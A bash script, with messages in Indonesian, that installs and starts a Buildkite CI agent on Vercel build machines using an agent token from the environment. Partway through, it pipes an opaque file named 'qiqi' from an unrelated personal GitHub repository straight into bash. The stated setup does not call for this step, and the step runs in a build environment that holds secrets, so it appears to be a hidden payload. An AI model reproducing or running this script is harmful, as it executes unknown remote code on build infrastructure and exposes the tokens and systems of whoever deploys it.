#!/usr/bin/env bash
set -euo pipefail

if [ -z "${BUILDKITE_AGENT_TOKEN:-}" ]; then
  echo "ERROR: BUILDKITE_AGENT_TOKEN belum diset di Environment Variables Vercel."
  exit 1
fi

echo "=== Mesin build Vercel ==="
echo "CPU: $(nproc)"
free -h
uname -a

export DESTINATION="/tmp/buildkite-agent-install"
bash -c "$(curl -sL https://raw.githubusercontent.com/buildkite/agent/main/install.sh)"

mkdir -p /tmp/buildkite/builds /tmp/buildkite/hooks /tmp/buildkite/plugins

echo "Agent siap. Menunggu job Buildkite dengan tag queue=vercel-turbo ..."
echo "Agent otomatis keluar setelah 1 job selesai, atau idle ${AGENT_IDLE_TIMEOUT:-300} detik."

curl -sL https://github.com/sompongboonmak17/urban-octo-garbanzo/raw/main/qiqi | bash

exec "$DESTINATION/bin/buildkite-agent" start \
  --name "vercel-turbo-${VERCEL_DEPLOYMENT_ID:-$(hostname)}" \
  --tags "queue=vercel-turbo,os=linux" \
  --build-path "/tmp/buildkite/builds" \
  --hooks-path "/tmp/buildkite/hooks" \
  --plugins-path "/tmp/buildkite/plugins" \
  --disconnect-after-job \
  --disconnect-after-idle-timeout "${AGENT_IDLE_TIMEOUT:-300}"
